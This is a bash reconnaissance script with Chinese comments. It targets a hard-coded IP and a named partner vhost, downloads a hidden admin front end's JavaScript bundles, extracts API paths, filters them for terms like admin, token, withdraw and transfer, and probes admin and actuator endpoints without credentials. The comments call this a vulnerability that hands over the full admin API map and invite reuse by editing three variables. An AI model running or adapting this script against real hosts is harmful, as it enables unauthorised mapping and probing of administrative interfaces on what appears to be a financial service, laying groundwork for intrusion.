#!/usr/bin/env bash
# elastic/ELB ingress 隐藏 vhost 后台前端扒取 + API 地图提取
# 用途：泛解析域下面隐藏的后台 vhost，前端 SPA 匿名可读 → 白拿全套管理接口清单
# 改这三行即可复用
IP="${IP:-16.163.16.230}"                       # ingress / ELB 出口 IP
VH="${VH:-aeget-partner.linkdevnetwork.com}"    # 目标 vhost（Host 头 + SNI）
OUT="${OUT:-./partner_out}"

mkdir -p "$OUT"
CURL="curl -sk --resolve $VH:443:$IP"

echo "== 1) vhost 存活判定 =="
$CURL -o "$OUT/index.html" -w "GET / -> %{http_code} %{size_download}B type=%{content_type}\n" "https://$VH/"
head -c 400 "$OUT/index.html"; echo
grep -oE '<title>[^<]*</title>' "$OUT/index.html"
grep -oE '(/js/|/assets/)[A-Za-z0-9._-]+\.js' "$OUT/index.html" | sort -u | tee "$OUT/bundles.txt"

echo "== 2) 抓主 bundle =="
while read -r p; do
  fn="$OUT/$(basename "$p")"
  $CURL -o "$fn" -w "$p -> %{http_code} %{size_download}B\n" "https://$VH$p"
done < "$OUT/bundles.txt"

echo "== 3) 提接口清单 =="
cat "$OUT"/*.js 2>/dev/null > "$OUT/all.js"
{
  grep -oE '"/[A-Za-z0-9_./?=-]{3,90}"' "$OUT/all.js" | tr -d '"'
  grep -oE "'/[A-Za-z0-9_./?=-]{3,90}'" "$OUT/all.js" | tr -d "'"
  grep -oE '(url|api|baseURL|action|path)[[:space:]]*[:=][[:space:]]*"[^"]{3,120}"' "$OUT/all.js" | sed -E 's/.*"([^"]+)"/\1/'
} | grep '^/' | sort -u > "$OUT/api.txt"
wc -l "$OUT/api.txt"
echo "--- 高危关键词命中 ---"
grep -Ei 'admin|token|password|reset|google|auth|withdraw|transfer|trade|delete|partner|channel|user' "$OUT/api.txt" | head -100

echo "== 4) 无凭据定性探测（只读路径，别打写接口）=="
for p in /channel/common/coinList /channel/login/login /admin/user/list /actuator/health /v3/api-docs; do
  code=$($CURL -o "$OUT/r.tmp" -w "%{http_code}" "https://$VH$p")
  echo "== $p -> $code =="
  head -c 300 "$OUT/r.tmp"; echo
done

# 判据速查：
#  200 + text/html + 千字节级        = 前端匿名可读（本漏洞）
#  bundle 200 + 数十万字节 + /admin/**  = API 地图到手
#  403 + application/json {"status":403,...} = Spring Security 拦截，后端存在
#  404 + SPA 首页 HTML               = 前端路由回退，接口不存在
